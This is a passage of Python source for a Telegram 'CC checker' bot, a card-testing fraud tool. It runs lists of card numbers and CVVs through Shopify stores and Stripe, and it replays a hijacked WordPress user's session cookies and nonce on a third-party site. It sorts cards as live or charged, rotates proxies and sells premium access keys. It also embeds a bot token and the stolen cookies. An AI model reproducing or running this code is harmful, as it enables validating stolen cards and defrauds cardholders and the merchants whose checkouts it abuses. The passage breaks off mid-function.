#!/usr/bin/env python3
"""
╔══════════════════════════════════════╗
║   SHOPI_V7 — CC Checker Bot          ║
║   Owner : @zyeleo  │ Chan: @zyeleos  ║
║   Engine: aiogram 3.x (async)        ║
╚══════════════════════════════════════╝

V7.2:
  • Error cards retried 3x before counted as error.
  • Every crash path wrapped — polling never dies.
  • Dashboard price row fixed, hit builder robust.
  • Callback handlers hardened, FSM safe, file IO guarded.
"""
import asyncio, io, itertools, json, logging, os, random, re, sqlite3
import string, threading, time, uuid
from datetime import datetime, timezone, timedelta
from html import escape as _html_escape
from typing import Optional

import aiohttp
import requests

from aiogram import Bot, Dispatcher, Router, F, types
from aiogram.client.default import DefaultBotProperties
from aiogram.enums import ParseMode
from aiogram.exceptions import TelegramConflictError, TelegramAPIError
from aiogram.filters import Command, CommandStart
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import State, StatesGroup
from aiogram.fsm.storage.memory import MemoryStorage
from aiogram.types import (
    Message, CallbackQuery, InlineKeyboardMarkup, InlineKeyboardButton,
    BufferedInputFile,
)
from aiogram.utils.keyboard import InlineKeyboardBuilder

# ══════════════════════════════════════════════════════════════════════════════
# CONFIG
# ══════════════════════════════════════════════════════════════════════════════
BOT_TOKEN   = os.environ.get("BOT_TOKEN",  "9239681137:AAFzBu1E9NFxPV9U3orHpGisUfpStS5jkto")
ADMIN_IDS   = [int(x) for x in os.environ.get("ADMIN_IDS", "6566026385").split(",") if x.strip().isdigit()]
BOT_NAME    = "ZYELEO_SHOPIv7"
OWNER_TG    = "@zyeleo"
OWNER_CHAN  = "@zyeleos"

API_TIMEOUT         = 60
MAX_THREADS         = 10
BULK_CHUNK          = 10_000
ERROR_RETRY_COUNT   = 3
ERROR_RETRY_DELAY   = 0.6
PROXY_PROBE_URL     = "https://api.ipify.org"
PROXY_PROBE_TIMEOUT = 8
PROXY_PROBE_PASSES  = 5
PROXY_SWEEP_SECS    = 3600
API_HEALTH_SECS     = 600
IST                 = timezone(timedelta(hours=5, minutes=30))

WELCOME_KEY_PLAN    = "premium"
WELCOME_KEY_DAYS    = 1
WELCOME_KEY_MAX_U   = 1

F_SITES = "sites.json"
F_APIS  = "api.json"
F_PROXY = "proxy.json"

SEED_APIS = [
    "https://zyeleo-api.onrender.com",
    "https://zyeleo-api-1.onrender.com",
    "https://zyeleo-api-1-mslc.onrender.com",
    "https://zyeleo-api-3.onrender.com",
    "https://zyeleo-api-4.onrender.com",
    "https://zyeleo-api-5.onrender.com",
    "https://zyeleo-api-6.onrender.com",
    "https://zyeleo-api-7.onrender.com",
    "https://zyeleo-api-8.onrender.com",
    "https://zyeleo-api-9.onrender.com",
    "https://zyeleo-api-10.onrender.com",
    "https://zyeleo-api-11.onrender.com",
    "https://zyeleo-api-12.onrender.com",
    "https://zyeleo-api2.onrender.com",
    "https://zyeleo-api3.onrender.com",
]

SEED_SITES = [
    "https://bookshelfthomasville.com",
    "https://cboystv.com",
    "https://askunclejack.com",
    "https://aprimitiveplacemagazine.com",
    "https://clumpies.com",
    "https://christ-in-youth.myshopify.com",
    "https://crownline-apparel.myshopify.com",
    "https://eclipsegrafx.myshopify.com",
    "https://coronadobrewing.com",
    "https://erikakellybooks.com",
    "https://goddess-creations-8093.myshopify.com",
    "https://ezrapress.ca",
    "https://ipibooks.com",
    "https://jauntcoffee.com",
    "https://just-t.com",
    "https://impactgel.com",
    "https://lilsweettreat.com",
    "https://makeup101.com",
    "https://mama-meals.com",
    "https://magneticjewelrysupply.myshopify.com",
    "https://momoslimes.com",
    "https://nicolefiorina.com",
    "https://sandiegowavefc.store",
    "https://recapmasonjars.com",
    "https://picapicatx.com",
]

SEED_AU_GATEWAYS = [
    {
        "name": "EarlyLearning",
        "pk_key": "pk_test_51LGShDDyaLrjkeNa24KnDiDeOZekDxWCD9SBHcLjE46W7sNtjUXoqTpKuoRYUSA8TDzoaVdVCAqA6OCTiNef3hOj00aI7mpqEd",
        "ajax_url": "https://earlylearningcafe.com/wp-admin/admin-ajax.php",
        "nonce": "05797cb7f0",
        "cookies": {
            "wordpress_sec_501af1f0f253ec649f322a4d5f08b584": "ahmedsarla%7C1776181894%7CW2nHIaScykhr6hjUSUnl6RkYQUeNIVj4yXRLpbTvgr0%7C32b89c3ca1d4c97d7b6f5c1d5c56bcd834c0d920f871ba6c5766a223336b00e3",
            "__wpdm_client": "965d4edd035a3fac1e14e6fc7fde0c38",
            "wordpress_logged_in_501af1f0f253ec649f322a4d5f08b584": "ahmedsarla%7C1776181894%7CW2nHIaScykhr6hjUSUnl6RkYQUeNIVj4yXRLpbTvgr0%7C36ac8c246cdd632d00499205912dea2b04df6b45ea9483a4674b8d0b8b834951",
        },
    },
]

# ══════════════════════════════════════════════════════════════════════════════
# FILE PERSISTENCE
# ══════════════════════════════════════════════════════════════════════════════
_file_locks = {
    F_SITES: asyncio.Lock(),
    F_APIS:  asyncio.Lock(),
    F_PROXY: asyncio.Lock(),
}

def _read_lines(path: str) -> list[str]:
    try:
        if not os.path.exists(path): return []
        with open(path, "r", encoding="utf-8") as f:
            return [l.strip() for l in f if l.strip()]
    except Exception:
        return []

def _write_lines(path: str, lines: list[str]):
    try:
        tmp = path + ".tmp"
        with open(tmp, "w", encoding="utf-8") as f:
            for l in lines:
                f.write(l + "\n")
        os.replace(tmp, path)
    except Exception as e:
        log.warning(f"_write_lines({path}): {e}")

def _append_line(path: str, line: str) -> bool:
    line = line.strip()
    if not line: return False
    existing = _read_lines(path)
    if line in existing: return False
    existing.append(line)
    _write_lines(path, existing)
    return True

def _remove_line(path: str, line: str) -> bool:
    line = line.strip()
    existing = _read_lines(path)
    if line not in existing: return False
    existing = [x for x in existing if x != line]
    _write_lines(path, existing)
    return True

def _seed_files_if_missing():
    try:
        if not os.path.exists(F_SITES) or not _read_lines(F_SITES):
            _write_lines(F_SITES, SEED_SITES)
        if not os.path.exists(F_APIS) or not _read_lines(F_APIS):
            _write_lines(F_APIS, SEED_APIS)
        if not os.path.exists(F_PROXY):
            _write_lines(F_PROXY, [])
    except Exception as e:
        log.warning(f"seed: {e}")

# ══════════════════════════════════════════════════════════════════════════════
# LOGGING (must be before any log call)
# ══════════════════════════════════════════════════════════════════════════════
logging.basicConfig(format="%(asctime)s [%(levelname)s] %(message)s", level=logging.INFO)
log = logging.getLogger(__name__)

_seed_files_if_missing()

# ══════════════════════════════════════════════════════════════════════════════
# SMALL-CAPS
# ══════════════════════════════════════════════════════════════════════════════
SMALL_CAPS = str.maketrans({
    'a':'ᴀ','b':'ʙ','c':'ᴄ','d':'ᴅ','e':'ᴇ','f':'ꜰ','g':'ɢ','h':'ʜ','i':'ɪ',
    'j':'ᴊ','k':'ᴋ','l':'ʟ','m':'ᴍ','n':'ɴ','o':'ᴏ','p':'ᴘ','q':'ǫ','r':'ʀ',
    's':'ꜱ','t':'ᴛ','u':'ᴜ','v':'ᴠ','w':'ᴡ','x':'x','y':'ʏ','z':'ᴢ',
    'A':'ᴀ','B':'ʙ','C':'ᴄ','D':'ᴅ','E':'ᴇ','F':'ꜰ','G':'ɢ','H':'ʜ','I':'ɪ',
    'J':'ᴊ','K':'ᴋ','L':'ʟ','M':'ᴍ','N':'ɴ','O':'ᴏ','P':'ᴘ','Q':'ǫ','R':'ʀ',
    'S':'ꜱ','T':'ᴛ','U':'ᴜ','V':'ᴠ','W':'ᴡ','X':'x','Y':'ʏ','Z':'ᴢ',
})

def to_styled(text: str) -> str:
    return _html_escape(text.translate(SMALL_CAPS))

# ══════════════════════════════════════════════════════════════════════════════
# UI
# ══════════════════════════════════════════════════════════════════════════════
D1 = "━━━━━━━━━━━━━━━━━━━━"
D2 = "────────────────────"

def panel(title: str, body: str, footer: str = "") -> str:
    lines = [f"<blockquote><b>{D1}", f"⚡ {title}", f"{D1}", body]
    if footer:
        lines += [D2, footer]
    lines.append(f"{D1}</b></blockquote>")
    return "\n".join(lines)

def ist_now() -> str:
    return datetime.now(IST).strftime("%I:%M:%S %p IST")

def ist_elapsed(ts: int) -> str:
    try:
        s = int(time.time()) - int(ts or 0)
        if s < 0: s = 0
        return f"{s//3600:02d}:{(s%3600)//60:02d}:{s%60:02d}"
    except Exception:
        return "00:00:00"

def btn(text: str, cb: str = None, url: str = None, style: str = None) -> InlineKeyboardButton:
    kw = {"text": text}
    if cb:  kw["callback_data"] = cb
    if url: kw["url"] = url
    try:
        return InlineKeyboardButton(**kw, style=style) if style else InlineKeyboardButton(**kw)
    except Exception:
        return InlineKeyboardButton(**kw)

# ══════════════════════════════════════════════════════════════════════════════
# DATABASE
# ══════════════════════════════════════════════════════════════════════════════
DB   = "shopii_v7.db"
_dbl = threading.Lock()

def dbc():
    c = sqlite3.connect(DB, check_same_thread=False, timeout=30)
    c.row_factory = sqlite3.Row
    return c

def db_init():
    try:
        with dbc() as c:
            c.executescript("""
            CREATE TABLE IF NOT EXISTS users (
                uid INTEGER PRIMARY KEY, username TEXT,
                plan TEXT DEFAULT 'free', expires INTEGER DEFAULT 0,
                created INTEGER DEFAULT 0
            );
            CREATE TABLE IF NOT EXISTS keys (
                key TEXT PRIMARY KEY, plan TEXT, days INTEGER, max_users INTEGER,
                used INTEGER DEFAULT 0, created_by INTEGER, created INTEGER
            );
            CREATE TABLE IF NOT EXISTS key_redeems (
                key TEXT, uid INTEGER, ts INTEGER, PRIMARY KEY(key, uid)
            );
            CREATE TABLE IF NOT EXISTS sessions (
                uid INTEGER PRIMARY KEY,
                checked INTEGER DEFAULT 0, approved INTEGER DEFAULT 0,
                charged INTEGER DEFAULT 0, threeds INTEGER DEFAULT 0,
                dead INTEGER DEFAULT 0, errors INTEGER DEFAULT 0,
                start_ts INTEGER DEFAULT 0, active INTEGER DEFAULT 0,
                msg_id INTEGER DEFAULT 0, chat_id INTEGER DEFAULT 0
            );
            CREATE TABLE IF NOT EXISTS usage (
                uid INTEGER, date TEXT,
                bulk INTEGER DEFAULT 0, single INTEGER DEFAULT 0,
                PRIMARY KEY(uid,date)
            );
            CREATE TABLE IF NOT EXISTS au_gateways (
                name TEXT PRIMARY KEY, pk_key TEXT, ajax_url TEXT, nonce TEXT,
                cookies TEXT, enabled INTEGER DEFAULT 1, created INTEGER
            );
            CREATE TABLE IF NOT EXISTS bin_cache (
                b6 TEXT PRIMARY KEY, info TEXT, ts INTEGER
            );
            """)
            for g in SEED_AU_GATEWAYS:
                try:
                    c.execute("""INSERT OR IGNORE INTO au_gateways(name,pk_key,ajax_url,nonce,cookies,enabled,created)
                                 VALUES(?,?,?,?,?,1,?)""",
                              (g["name"], g["pk_key"], g["ajax_url"], g["nonce"],
                               json.dumps(g["cookies"]), int(time.time())))
                except Exception: pass
    except Exception as e:
        log.error(f"db_init: {e}")

db_init()

def _row_dict(row):
    return dict(row) if row else None

def db_upsert_user(uid, uname):
    try:
        with _dbl, dbc() as c:
            c.execute("""INSERT INTO users(uid,username,created) VALUES(?,?,?)
                         ON CONFLICT(uid) DO UPDATE SET username=excluded.username""",
                      (uid, uname or str(uid), int(time.time())))
    except Exception as e: log.warning(f"upsert_user: {e}")

def db_get_user(uid):
    try:
        with dbc() as c: return c.execute("SELECT * FROM users WHERE uid=?", (uid,)).fetchone()
    except Exception: return None

def db_set_plan(uid, plan, days):
    try:
        exp = int(time.time()) + days * 86400
        with _dbl, dbc() as c:
            c.execute("UPDATE users SET plan=?,expires=? WHERE uid=?", (plan,exp,uid))
    except Exception as e: log.warning(f"set_plan: {e}")

def db_is_premium(uid):
    try:
        if uid in ADMIN_IDS: return True
        u = db_get_user(uid)
        if not u: return False
        return u["plan"] in ("premium","admin") and (u["expires"]==0 or u["expires"] > int(time.time()))
    except Exception: return False

def db_plan_label(uid):
    try:
        if uid in ADMIN_IDS: return "👑 Aᴅᴍɪɴ"
        u = db_get_user(uid)
        if u and u["plan"] in ("premium","admin") and (u["expires"]==0 or u["expires"] > int(time.time())):
            return "💎 Pʀᴇᴍɪᴜᴍ"
    except Exception: pass
    return "🆓 Fʀᴇᴇ"

def db_save_key(key, plan, days, max_u, uid):
    try:
        with _dbl, dbc() as c:
            c.execute("INSERT INTO keys VALUES(?,?,?,?,0,?,?)",
                      (key,plan,days,max_u,uid,int(time.time())))
    except Exception as e: log.warning(f"save_key: {e}")

def db_redeem_key(key, uid):
    try:
        with _dbl, dbc() as c:
            row = c.execute("SELECT * FROM keys WHERE key=?", (key,)).fetchone()
            if not row: return None, "invalid"
            already = c.execute("SELECT 1 FROM key_redeems WHERE key=? AND uid=?",
                                (key, uid)).fetchone()
            if already: return None, "already_redeemed_by_you"
            used = c.execute("SELECT COUNT(*) FROM key_redeems WHERE key=?",
                             (key,)).fetchone()[0]
            if used >= row["max_users"]: return None, "used"
            c.execute("INSERT INTO key_redeems(key,uid,ts) VALUES(?,?,?)",
                      (key, uid, int(time.time())))
            c.execute("UPDATE keys SET used = used + 1 WHERE key=?", (key,))
            return dict(row), "ok"
    except Exception as e:
        log.warning(f"redeem_key: {e}")
        return None, "error"

def db_gen_public_key(uid):
    try:
        with _dbl, dbc() as c:
            hit = c.execute("SELECT 1 FROM key_redeems WHERE uid=?", (uid,)).fetchone()
            if hit: return None
            slug = "SOLO" if WELCOME_KEY_MAX_U == 1 else "PUBLIC"
            rand = "".join(random.choices(string.ascii_uppercase+string.digits, k=8))
            k = f"{slug}-{rand}-{WELCOME_KEY_DAYS}D-{WELCOME_KEY_MAX_U}U"
            c.execute("INSERT INTO keys VALUES(?,?,?,?,0,?,?)",
                      (k, WELCOME_KEY_PLAN, WELCOME_KEY_DAYS, WELCOME_KEY_MAX_U, 0, int(time.time())))
            return k
    except Exception as e:
        log.warning(f"gen_public_key: {e}")
        return None

def db_recent_keys(limit=30):
    try:
        with dbc() as c:
            return c.execute("SELECT * FROM keys ORDER BY created DESC LIMIT ?", (limit,)).fetchall()
    except Exception: return []

def db_session_init(uid, chat_id, msg_id):
    try:
        with _dbl, dbc() as c:
            c.execute("""INSERT INTO sessions(uid,checked,approved,charged,threeds,dead,errors,start_ts,active,msg_id,chat_id)
                         VALUES(?,0,0,0,0,0,0,?,1,?,?)
                         ON CONFLICT(uid) DO UPDATE SET
                         checked=0,approved=0,charged=0,threeds=0,dead=0,errors=0,
                         start_ts=excluded.start_ts,active=1,msg_id=excluded.msg_id,chat_id=excluded.chat_id""",
                      (uid,int(time.time()),msg_id,chat_id))
    except Exception as e: log.warning(f"session_init: {e}")

def db_session_tick(uid, field):
    try:
        with _dbl, dbc() as c:
            c.execute(f"UPDATE sessions SET {field}={field}+1,checked=checked+1 WHERE uid=?", (uid,))
    except Exception: pass

def db_session_close(uid):
    try:
        with _dbl, dbc() as c:
            c.execute("UPDATE sessions SET active=0 WHERE uid=?", (uid,))
    except Exception: pass

def db_session_get(uid):
    try:
        with dbc() as c: return c.execute("SELECT * FROM sessions WHERE uid=?", (uid,)).fetchone()
    except Exception: return None

def db_add_usage(uid, is_bulk, count=1):
    try:
        if db_is_premium(uid): return
        today = datetime.now(IST).strftime("%Y-%m-%d")
        with _dbl, dbc() as c:
            c.execute("INSERT OR IGNORE INTO usage(uid,date) VALUES(?,?)", (uid,today))
            field = "bulk" if is_bulk else "single"
            c.execute(f"UPDATE usage SET {field}={field}+? WHERE uid=? AND date=?", (count,uid,today))
    except Exception: pass

def db_stats():
    try:
        with dbc() as c:
            tu = c.execute("SELECT COUNT(*) FROM users").fetchone()[0]
            tp = c.execute("SELECT COUNT(*) FROM users WHERE plan='premium' AND expires>?",
                           (int(time.time()),)).fetchone()[0]
            tk = c.execute("SELECT COUNT(*) FROM keys").fetchone()[0]
            tag = c.execute("SELECT COUNT(*) FROM au_gateways WHERE enabled=1").fetchone()[0]
        return tu, tp, tk, tag
    except Exception:
        return 0, 0, 0, 0

def db_all_users():
    try:
        with dbc() as c:
            return c.execute("SELECT uid,username,plan,expires FROM users ORDER BY created DESC LIMIT 50").fetchall()
    except Exception: return []

def db_all_uids():
    try:
        with dbc() as c:
            return [r["uid"] for r in c.execute("SELECT uid FROM users").fetchall()]
    except Exception: return []

def db_au_gateways(enabled_only=True):
    try:
        q = "SELECT * FROM au_gateways WHERE enabled=1" if enabled_only else "SELECT * FROM au_gateways"
        with dbc() as c: return [dict(r) for r in c.execute(q).fetchall()]
    except Exception: return []

def db_add_au_gateway(name, pk_key, ajax_url, nonce, cookies_json):
    try:
        with _dbl, dbc() as c:
            try:
                c.execute("""INSERT INTO au_gateways(name,pk_key,ajax_url,nonce,cookies,enabled,created)
                             VALUES(?,?,?,?,?,1,?)""",
                          (name, pk_key, ajax_url, nonce, cookies_json, int(time.time())))
                return True
            except sqlite3.IntegrityError:
                c.execute("""UPDATE au_gateways SET pk_key=?, ajax_url=?, nonce=?, cookies=?, enabled=1
                             WHERE name=?""", (pk_key, ajax_url, nonce, cookies_json, name))
                return True
    except Exception as e:
        log.warning(f"add_au_gateway: {e}")
        return False

def db_del_au_gateway(name):
    try:
        with _dbl, dbc() as c:
            return c.execute("DELETE FROM au_gateways WHERE name=?", (name,)).rowcount
    except Exception: return 0

def db_bin_get(b6):
    try:
        with dbc() as c:
            row = c.execute("SELECT info, ts FROM bin_cache WHERE b6=?", (b6,)).fetchone()
            if row and (time.time() - row["ts"]) < 86400 * 7:
                return row["info"]
    except Exception: pass
    return None

def db_bin_set(b6, info):
    try:
        with _dbl, dbc() as c:
            c.execute("INSERT OR REPLACE INTO bin_cache(b6,info,ts) VALUES(?,?,?)",
                      (b6, info, int(time.time())))
    except Exception: pass

# ══════════════════════════════════════════════════════════════════════════════
# RUNTIME
# ══════════════════════════════════════════════════════════════════════════════
_api_lock   = threading.Lock()
_site_lock  = threading.Lock()
_api_cycle  = None
_site_cycle = None

_bulk_active:   dict[int, bool]              = {}
_bulk_stop:     dict[int, threading.Event]    = {}
_running_tasks: dict[int, set]                = {}
_user_cards:    dict[int, dict]               = {}

_api_alive:  dict[str, bool] = {}
_api_fails:  dict[str, int]  = {}
_api_lastp:  dict[str, int]  = {}

def _refresh_api():
    global _api_cycle
    try:
        with _api_lock:
            urls = [u for u in _read_lines(F_APIS) if _api_alive.get(u, True)]
            _api_cycle = itertools.cycle(urls) if urls else None
    except Exception: pass

def _next_api() -> str:
    try:
        with _api_lock:
            if _api_cycle is None: _refresh_api()
            try: return next(_api_cycle) if _api_cycle else ""
            except StopIteration: return ""
    except Exception: return ""

def _refresh_sites():
    global _site_cycle
    try:
        with _site_lock:
            urls = _read_lines(F_SITES)
            _site_cycle = itertools.cycle(urls) if urls else None
    except Exception: pass

def _next_site() -> str:
    try:
        with _site_lock:
            if _site_cycle is None: _refresh_sites()
            try: return next(_site_cycle) if _site_cycle else ""
            except StopIteration: return ""
    except Exception: return ""

def _mark_api(url: str, alive: bool):
    try:
        _api_alive[url] = alive
        if alive:
            _api_fails[url] = 0
        else:
            _api_fails[url] = _api_fails.get(url, 0) + 1
        _api_lastp[url] = int(time.time())
        _refresh_api()
    except Exception: pass

for u in _read_lines(F_APIS):
    _api_alive.setdefault(u, True)
    _api_fails.setdefault(u, 0)
    _api_lastp.setdefault(u, 0)
_refresh_api()
_refresh_sites()

# ══════════════════════════════════════════════════════════════════════════════
# PROXY UTILS
# ══════════════════════════════════════════════════════════════════════════════
def normalise_proxy(raw: str) -> str:
    try:
        raw = raw.strip()
        if not raw: return ""
        if re.match(r"^[a-z]+://", raw, re.I): return raw
        if "@" in raw: return "http://" + raw
        parts = raw.split(":")
        if len(parts) == 4: return f"http://{parts[2]}:{parts[3]}@{parts[0]}:{parts[1]}"
        if len(parts) == 2: return "http://" + raw
        return raw
    except Exception: return ""

async def _probe_proxy_once(proxy: str) -> bool:
    try:
        async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=PROXY_PROBE_TIMEOUT)) as s:
            async with s.get(PROXY_PROBE_URL, proxy=proxy) as r:
                return 200 <= r.status < 300
    except Exception:
        return False

async def _probe_proxy(proxy: str) -> bool:
    ok = 0
    for _ in range(PROXY_PROBE_PASSES):
        try:
            if await _probe_proxy_once(proxy): ok += 1
        except Exception: pass
        await asyncio.sleep(0.15)
    return ok >= 3

# ══════════════════════════════════════════════════════════════════════════════
# BIN LOOKUP
# ══════════════════════════════════════════════════════════════════════════════
def _extract_b6(text: str) -> str:
    try:
        if not text: return ""
        t = text.strip()
        parts = re.split(r"[|\s:/]+", t)
        cand = parts[0].strip()
        if cand.isdigit() and 6 <= len(cand) <= 19: return cand[:6]
        m = re.search(r"\d{6,19}", t)
        return m.group(0)[:6] if m else ""
    except Exception: return ""

async def _lookup_bin(b6: str) -> str:
    try:
        b6 = b6[:6]
        if not b6.isdigit() or len(b6) < 6: return "Invalid BIN"
        cached = db_bin_get(b6)
        if cached: return cached
        urls = [f"https://lookup.binlist.net/{b6}", f"https://bins.antipublic.cc/bins/{b6}"]
        for u in urls:
            try:
                async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=6)) as s:
                    async with s.get(u, headers={"Accept-Version":"3","User-Agent":"Mozilla/5.0"}) as r:
                        if r.status != 200: continue
                        d = await r.json(content_type=None)
                        if not d: continue
                        scheme = (d.get("scheme") or d.get("brand") or "").upper()
                        bank   = (d.get("bank") or {}).get("name","") if isinstance(d.get("bank"), dict) else (d.get("bank","") or "")
                        country= (d.get("country") or {}).get("name","") if isinstance(d.get("country"), dict) else (d.get("country","") or "")
                        emoji  = (d.get("country") or {}).get("emoji","") if isinstance(d.get("country"), dict) else ""
                        brand  = d.get("brand","") or ""
                        typ    = d.get("type","") or ""
                        level  = d.get("level","") or ""
                        bits = [x for x in [scheme, level.title(), typ.title(), brand.title(), bank, country, emoji] if x]
                        info = " ▸ ".join(bits) or "Unknown"
                        db_bin_set(b6, info)
                        return info
            except Exception:
                continue
    except Exception: pass
    return "Unknown"

# ══════════════════════════════════════════════════════════════════════════════
# SHOPIFY / STRIPE
# ══════════════════════════════════════════════════════════════════════════════
async def call_shopify(cc: str, site: str, proxy: str = "", stop: threading.Event = None) -> dict:
    try:
        attempts = 3
        for attempt in range(attempts):
            if stop and stop.is_set():
                return {"Response":"STOPPED","Status":"false"}
            api = _next_api()
            if not api: return {"Response":"NO_API","Status":"false"}
            payload = {"cc":cc,"site":site}
            if proxy: payload["proxy"] = proxy
            try:
                async with aiohttp.ClientSession() as s:
                    async with s.post(api.rstrip("/")+"/shopii", json=payload,
                                      timeout=aiohttp.ClientTimeout(total=API_TIMEOUT)) as r:
                        try:
                            data = await r.json(content_type=None)
                        except Exception:
                            data = {"Response": f"HTTP_{r.status}", "Status": "false"}
                        kind = classify(data)
                        if kind == "error":
                            _mark_api(api, False)
                            if attempt < attempts - 1: continue
                        else:
                            _mark_api(api, True)
                        return data
            except asyncio.TimeoutError:
                _mark_api(api, False)
                if attempt < attempts - 1: continue
                return {"Response":"NET_TIMEOUT","Status":"false"}
            except Exception:
                _mark_api(api, False)
                if attempt < attempts - 1: continue
                return {"Response":"NET_ERROR","Status":"false"}
        return {"Response":"FAILED","Status":"false"}
    except Exception as e:
        log.warning(f"call_shopify crash: {e}")
        return {"Response":"FAILED","Status":"false"}

UA_MOBILE = ('Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 '
             '(KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36')

def check_stripe_auth_sync(cc_full: str, gateways: list, proxy: str = "",
                           stop: threading.Event = None) -> dict:
    try:
        parts = cc_full.strip().split('|')
        cc, mm, yy, cvv = parts[0], parts[1], parts[2], parts[3].replace('.', '')
    except Exception:
        return {"Response":"Invalid format","Status":"false","Kind":"ERROR","Brand":"UNKNOWN"}

    try:
        session = requests.Session()
        if proxy: session.proxies = {"http": proxy, "https": proxy}
    except Exception:
        return {"Response":"Session error","Status":"false","Kind":"ERROR","Brand":"UNKNOWN"}

    for gw in gateways:
        try:
            if stop and stop.is_set():
                return {"Response":"STOPPED","Status":"false","Kind":"ERROR","Brand":"UNKNOWN"}
            current_pk    = gw.get("pk_key","") or ""
            ajax_url      = gw.get("ajax_url","") or ""
            current_nonce = gw.get("nonce","") or ""
            if not current_pk: continue
            try:
                cookies = json.loads(gw.get("cookies") or "{}")
                for k, v in cookies.items(): session.cookies.set(k, str(v))
            except Exception: pass
            guid = str(uuid.uuid4()); muid = str(uuid.uuid4()); sid = str(uuid.uuid4())
            ele_id = f"src_{random.getrandbits(128):032x}"

            h1 = {'User-Agent':UA_MOBILE,'Accept':'application/json',
                  'Referer':'https://js.stripe.com/',
                  'Content-Type':'application/x-www-form-urlencoded',
                  'Origin':'https://js.stripe.com'}
            d1 = {
                'type':'card','card[number]':cc,'card[cvc]':cvv,
                'card[exp_year]':yy,'card[exp_month]':mm,
                'allow_redisplay':'unspecified',
                'billing_details[address][postal_code]':str(random.randint(10000,99999)),
                'billing_details[address][country]':'US',
                'payment_user_agent':'stripe.js/c1fbe29896; stripe-js-v3/c1fbe29896; payment-element; deferred-intent',
                'time_on_page':str(random.randint(10000,99999)),
                'client_attribution_metadata[client_session_id]':ele_id,
                'client_attribution_metadata[merchant_integration_source]':'elements',
                'client_attribution_metadata[merchant_integration_subtype]':'payment-element',
                'client_attribution_metadata[merchant_integration_version]':'2021',
                'guid':guid,'muid':muid,'sid':sid,
                'key':current_pk,'_stripe_version':'2024-06-20',
            }
            r1 = session.post('https://api.stripe.com/v1/payment_methods',
                              headers=h1, data=d1, timeout=20)
            try: res1 = r1.json()
            except Exception: continue
            if "error" in res1:
                msg = res1["error"].get("message", "Declined")
                if "security code is" in msg.lower():
                    return {"Response":msg,"Status":"false","Kind":"LIVE",
                            "Brand":res1.get("card",{}).get("brand","UNKNOWN"),
                            "Gateway":f"Stripe Auth ▸ {gw.get('name','?')}"}
                continue
            pm_id = res1.get("id",""); brand = res1.get("card",{}).get("brand","UNKNOWN")
            if not pm_id: continue
            h2 = {'User-Agent':UA_MOBILE,'Accept':'*/*',
                  'Content-Type':'application/x-www-form-urlencoded; charset=UTF-8',
                  'X-Requested-With':'XMLHttpRequest','Referer':ajax_url}
            d2 = {'action':'create_and_confirm_setup_intent',
                  'wc-stripe-payment-method':pm_id,
                  'wc-stripe-payment-type':'card',
                  '_ajax_nonce':current_nonce}
            final_ajax = f"{ajax_url}?wc-ajax=wc_stripe_create_and_confirm_setup_intent"
            r2 = session.post(final_ajax, headers=h2, data=d2, timeout=25)
            if r2.status_code == 429: continue
            try: res2 = r2.json()
            except Exception: continue

            success    = res2.get('success', False)
            status_val = res2.get('data', {}).get('status', 'unknown')
            if success or status_val == 'succeeded':
                return {"Response":"Payment method added","Status":"true","Kind":"APPROVED",
                        "Brand":brand,"Gateway":f"Stripe Auth ▸ {gw.get('name','?')}"}
            try: msg = res2.get('data', {}).get('message', '') or res2.get('message', 'Declined')
            except Exception: msg = "Declined"
            ml = msg.lower()
            if "authenticate" in ml or "challenge" in ml or "3d" in ml:
                return {"Response":"3DS Required","Status":"false","Kind":"3DS",
                        "Brand":brand,"Gateway":f"Stripe Auth ▸ {gw.get('name','?')}"}
            if "security code is" in ml:
                return {"Response":msg,"Status":"false","Kind":"LIVE","Brand":brand,
                        "Gateway":f"Stripe Auth ▸ {gw.get('name','?')}"}
            return {"Response":msg or "Declined","Status":"false","Kind":"DECLINED",
                    "Brand":brand,"Gateway":f"Stripe Auth ▸ {gw.get('name','?')}"}
        except Exception as e:
            log.debug(f"AU gw {gw.get('name')} err: {e}")
            continue
    return {"Response":"All gateways failed","Status":"false","Kind":"ERROR","Brand":"UNKNOWN"}

def classify(r: dict) -> str:
    try:
        resp = r.get("Response",""); st = r.get("Status","false")
        if st=="true" or resp in ("ORDER_PAID","CHARGED","PAYMENT_SUCCESSFUL"): return "charged"
        if resp in ("APPROVED","INSUFFICIENT_FUNDS"): return "approved"
        if resp in ("3DS_REQUIRED","THREE_D_SECURE","AUTHENTICATION_REQUIRED"): return "threeds"
        if resp == "STOPPED": return "error"
        if any(x in resp for x in ("ERROR","TIMEOUT","NET_","PARSE","FAILED","NO_API","NO_PRODUCTS","HTTP_")): return "error"
        return "declined"
    except Exception:
        return "error"

def classify_au(r: dict) -> str:
    try:
        return {"APPROVED":"approved","LIVE":"approved","3DS":"threeds",
                "DECLINED":"dead","ERROR":"error"}.get(r.get("Kind","ERROR"),"error")
    except Exception: return "error"

# ══════════════════════════════════════════════════════════════════════════════
# CARD PARSER
# ══════════════════════════════════════════════════════════════════════════════
def parse_card(text: str) -> Optional[str]:
    try:
        parts = re.split(r"[|\s:/]+", text.strip())
        if len(parts) < 4 or not (13 <= len(parts[0]) <= 19 and parts[0].isdigit()): return None
        return f"{parts[0]}|{parts[1]}|{parts[2]}|{parts[3]}"
    except Exception: return None

def parse_cards(text: str) -> list:
    try:
        return [c for c in (parse_card(l.strip()) for l in text.splitlines()) if c]
    except Exception: return []

# ══════════════════════════════════════════════════════════════════════════════
# MESSAGE BUILDERS
# ══════════════════════════════════════════════════════════════════════════════
def _resp_icon(kind: str) -> str:
    return {"charged":"💎","approved":"✅","threeds":"🟡","declined":"❌","error":"🔴"}.get(kind,"⚪")

def _fmt_price(price, currency) -> str:
    try:
        if price is None or price == "": return ""
        return f"{float(price):.2f} {currency or ''}".strip()
    except (ValueError, TypeError):
        try: return f"{price} {currency or ''}".strip()
        except Exception: return ""

def build_dashboard(uname, uid, total, done, s, last_cc, last_resp, last_site,
                    gate="SHOPIFY", last_price=None, last_currency=""):
    try:
        pct  = f"{(done/total*100):.1f}" if total else "0.0"
        elap = ist_elapsed(s["start_ts"] if s else 0)
        site_short = last_site.replace("https://","").replace("http://","")[:36] if last_site else "—"
        status = "✅ Dᴏɴᴇ" if done >= total else "🔄 Cʜᴇᴄᴋɪɴɢ..."
        price_line = _fmt_price(last_price, last_currency)
        approved = s["approved"] if s else 0
        charged  = s["charged"] if s else 0
